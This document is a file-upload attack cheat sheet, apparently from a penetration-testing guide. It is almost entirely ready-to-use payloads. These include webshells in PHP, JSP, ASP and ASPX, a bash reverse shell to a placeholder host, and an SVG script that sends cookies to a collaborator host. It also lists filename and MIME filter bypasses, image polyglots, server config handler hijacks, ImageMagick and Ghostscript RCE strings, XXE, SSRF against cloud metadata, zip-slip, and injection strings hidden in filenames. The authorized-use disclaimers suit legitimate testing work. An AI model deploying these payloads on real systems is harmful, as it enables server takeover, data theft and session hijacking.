# Payloads & Cheatsheet

Copy-paste library: webshells (lab/authorized-use), the bypass-filename matrix, magic
bytes, MIME lists, SVG/polyglot generators, and config files. Swap `‹…›` placeholders.
Prefer the proof-only PoCs on client work; mark shells lab/authorized-use.

Legend: `‹…›` placeholder · `⚑` quirk · `★` high-signal.

---

## 1. Webshells (lab/authorized-use)

```php
# PHP — proof first
<?php echo 7*7; ?>
<?php phpinfo(); ?>
# PHP — command exec
<?php system($_GET['c']); ?>
<?php echo shell_exec($_REQUEST['c']); ?>
<?php passthru($_GET['c']); ?>
# PHP — no "<?php" (filter dodge)
<?=`$_GET[0]`?>
<script language="php">system($_GET['c']);</script>
```
```jsp
<%@ page import="java.util.*,java.io.*"%><%
Process p=Runtime.getRuntime().exec(request.getParameter("c"));
BufferedReader b=new BufferedReader(new InputStreamReader(p.getInputStream()));
String s;while((s=b.readLine())!=null)out.println(s);%>
```
```asp
<% eval request("c") %>                                   <!-- classic ASP -->
```
```aspx
<%@ Page Language="C#"%><%@ Import Namespace="System.Diagnostics"%><%
var p=new Process();p.StartInfo.FileName="cmd.exe";p.StartInfo.Arguments="/c "+Request["c"];
p.StartInfo.RedirectStandardOutput=true;p.StartInfo.UseShellExecute=false;p.Start();
Response.Write(p.StandardOutput.ReadToEnd());%>
```
```php
# Reverse shell (lab/authorized-use only; outbound must be allowed)
<?php exec("bash -c 'bash -i >& /dev/tcp/‹YOUR-HOST›/‹PORT› 0>&1'"); ?>
```

---

## 2. Bypass-filename matrix

Base: `shell.php` (swap `php`→`asp`/`aspx`/`jsp` per stack; swap payload ext per blocklist).

```
# alternate executable extensions
shell.phtml  shell.pht  shell.php3  shell.php4  shell.php5  shell.php7  shell.phar
shell.pgif   shell.inc  shell.phpt
shell.asp  shell.aspx  shell.asa  shell.asax  shell.cer  shell.ashx  shell.soap
shell.jsp  shell.jspx  shell.jspf  shell.jsw  shell.jsv

# case
shell.pHp   shell.PHP5   shell.AspX   shell.JsP   shell.PHtml

# double / reverse-double extension
shell.php.jpg   shell.jpg.php   shell.php.png   shell.phtml.gif

# null byte
shell.php%00.jpg   shell.php\x00.jpg   shell.asp%00.png

# trailing chars
shell.php.    shell.php%20    shell.php%0a    shell.php%0d%0a.jpg    shell.php......
shell.php/    shell.php.\     shell.php%2f

# non-recursive strip
shell.pphphp    shell.p.phphp    shell.phpphp

# NTFS ADS (IIS/Windows)
shell.asp::$DATA   shell.aspx::$DATA   shell.php::$DATA   shell.asp:.jpg   shell.asp::$DATA.

# separator / semicolon (IIS classic)
shell.asp;.jpg   shell.asp;1.jpg   shell.php;.gif

# right-to-left override (U+202E)
shell.%E2%80%AEphp.jpg

# url / double-url / overlong dot
shell%2Ephp   shell%252Ephp   shell%c0%aephp   shell%e0%80%aephp

# path-info split (Nginx + PHP-FPM cgi.fix_pathinfo)
/uploads/avatar.jpg/x.php        /uploads/avatar.jpg%00.php

# traversal / absolute (see 06)
../../../../var/www/html/shell.php     /var/www/html/shell.php     ..%2f..%2fshell.php

# IIS char conversion:  "  →  .    <  →  *    >  →  ?
```

---

## 3. Magic bytes / file signatures

Prepend the signature, then your payload (interpreter/parser tolerates the lead).

```
GIF87a           47 49 46 38 37 61            # GIF
GIF89a           47 49 46 38 39 61            # GIF (use "GIF89a;" so ';' ends the token)
JPEG             FF D8 FF E0 .. 4A 46 49 46   # ....JFIF  (or FF D8 FF E1 ..Exif)
PNG              89 50 4E 47 0D 0A 1A 0A      # .PNG....
BMP              42 4D                        # BM
PDF              25 50 44 46 2D               # %PDF-
ZIP/JAR/DOCX     50 4B 03 04                  # PK..
GZIP/TGZ         1F 8B                         
RAR              52 61 72 21 1A 07            # Rar!..
7Z               37 7A BC AF 27 1C            
WEBP(RIFF)       52 49 46 46 .. 57 45 42 50   # RIFF....WEBP
ELF              7F 45 4C 46                   
```
```
# minimal GIF that passes getimagesize() AND carries PHP:
GIF89a;<?php system($_GET['c']); ?>
# minimal JPEG prefix + PHP:
\xFF\xD8\xFF\xE0\x00\x10JFIF\x00\x01<?php system($_GET['c']); ?>
```

---

## 4. Content-Type (MIME) values

```
# claim these (allowed):
image/gif   image/png   image/jpeg   image/webp   image/svg+xml
# avoid / detect blocklists of these (PHP):
application/x-php   application/x-httpd-php   application/x-httpd-php-source
text/x-php   application/php   text/php   application/octet-stream
```

---

## 5. SVG payloads (XSS / XXE / SSRF)

```xml
<!-- XSS: onload -->
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)"/>

<!-- XSS: embedded script + exfil -->
<svg xmlns="http://www.w3.org/2000/svg"><script>
new Image().src='//‹COLLAB›/?c='+encodeURIComponent(document.cookie)</script></svg>

<!-- XXE: local file read when rendered server-side -->
<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg xmlns="http://www.w3.org/2000/svg" width="200" height="30"><text x="0" y="20">&xxe;</text></svg>

<!-- SSRF: fetch internal / metadata -->
<svg xmlns:xlink="http://www.w3.org/1999/xlink" xmlns="http://www.w3.org/2000/svg">
  <image xlink:href="http://169.254.169.254/latest/meta-data/" height="10" width="10"/></svg>
```

---

## 6. Polyglot & re-encode-surviving generators

```bash
# EXIF-embedded PHP (survives storage; trigger via LFI/handler) — 07/04
exiftool -Comment='<?php system($_GET[0]); __halt_compiler(); ?>' real.jpg
mv real.jpg avatar.gif

# simple image+PHP polyglot
printf 'GIF89a;\n<?php system($_GET["c"]); ?>\n' > poly.php

# classic re-encode-surviving generators (PayloadsAllTheThings "Upload Insecure Files"):
#   createPNGwithPLTE.php          → payload in PNG PLTE chunk
#   createBulletproofJPG.py        → JPEG that survives a specific resize
#   createGIFwithGlobalColorTable.php → payload in GIF global color table
```
```php
// phar-in-jpeg (build locally, phar.readonly=0) — 04 §3
$p=new Phar('x.phar');$p->startBuffering();
$p->addFromString('a','x');$p->setStub('GIF89a<?php __HALT_COMPILER();');
$p->setMetadata(new ‹Gadget›());$p->stopBuffering();
// then:  cat real.jpg x.phar > evil.jpg   ;  trigger: phar://uploads/evil.jpg/a
// gadget chains:  phpggc <chain> --phar -o evil.phar
```

---

## 7. Config-file payloads

```apache
# .htaccess — map an extension to PHP
AddType application/x-httpd-php .‹rce›
# or force the engine on everything:
<FilesMatch "\.(jpe?g|png|‹rce›)$">
  SetHandler application/x-httpd-php
</FilesMatch>
# or prepend an uploaded image as PHP:
php_value auto_prepend_file /var/www/uploads/shell.gif
```
```ini
# .user.ini (PHP-FPM/CGI)
auto_prepend_file=shell.gif
```
```ini
# uwsgi.ini — RCE on parse
[uwsgi]
foo = @(exec://whoami)
```
```xml
<!-- web.config (IIS) — handler mapping -->
<?xml version="1.0" encoding="UTF-8"?>
<configuration><system.webServer><handlers accessPolicy="Read, Script, Write">
  <add name="x" path="*.‹rce›" verb="*" modules="IsapiModule"
       scriptProcessor="%windir%\system32\inetsrv\asp.dll" resourceType="Unspecified"/>
</handlers></system.webServer></configuration>
```

---

## 8. Image / media parser payloads (see 07 for context + CVE links)

```
# ImageMagick MVG — RCE (ImageTragick CVE-2016-3714)
push graphic-context
viewbox 0 0 640 480
fill 'url(https://127.0.0.1/x.jpg"|bash -c "id > /tmp/o")'
pop graphic-context

# ImageMagick — SSRF
fill 'url(http://169.254.169.254/latest/meta-data/)'

# ImageMagick MSL — file read/write
<?xml version="1.0"?><image><read filename="/etc/passwd"/><write filename="/var/www/html/uploads/out.png"/></image>

# ImageMagick PNG file-read (CVE-2022-44268)
pngcrush -text a "profile" "/etc/passwd" exploit.png      # read via: identify -verbose out.png

# Ghostscript -dSAFER escape (%pipe%)
%!PS
mark /OutputFile (%pipe%id) currentdevice putdeviceprops

# ffmpeg HLS/concat file-read (CVE-2016-1897)
./gen_xbin_avi.py file:///etc/passwd out.avi
```

---

## 9. Archive / traversal / DoS

```bash
# zip-slip (lab) — member escapes extract root
python3 -c "import zipfile;z=zipfile.ZipFile('zs.zip','w');\
z.writestr('../../../../var/www/html/shell.php','<?php system(\$_GET[\"c\"]); ?>');z.close()"

# pixel-flood: craft a tiny file declaring huge dimensions (e.g. 0xFFFF x 0xFFFF)
# decompression bomb: a nested/high-ratio zip (keep low-rate; demo only)

# filename injection payloads
'"><img src=x onerror=alert(document.domain)>.png          # XSS in filename
image.png../../../../../../etc/passwd                      # traversal in name
poc'(select*from(select(sleep(10)))a)'.jpg                 # SQLi in name
; sleep 10 ;.png                                           # command injection in name
{{7*7}}.png                                                # SSTI in name
```

---

## 10. EICAR (AV probe)

```
X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*
```
Upload to learn whether AV runs and whether it blocks before or after storage (race
window → `06`).

> All shells/reverse shells are lab/authorized-use. On client work use the proof-only PoCs
> (`7*7`, `phpinfo()`, `id`, `curl ‹COLLAB›`, `alert(document.domain)`), target your own
> collaborator, keep DoS low-rate, and delete what you plant.
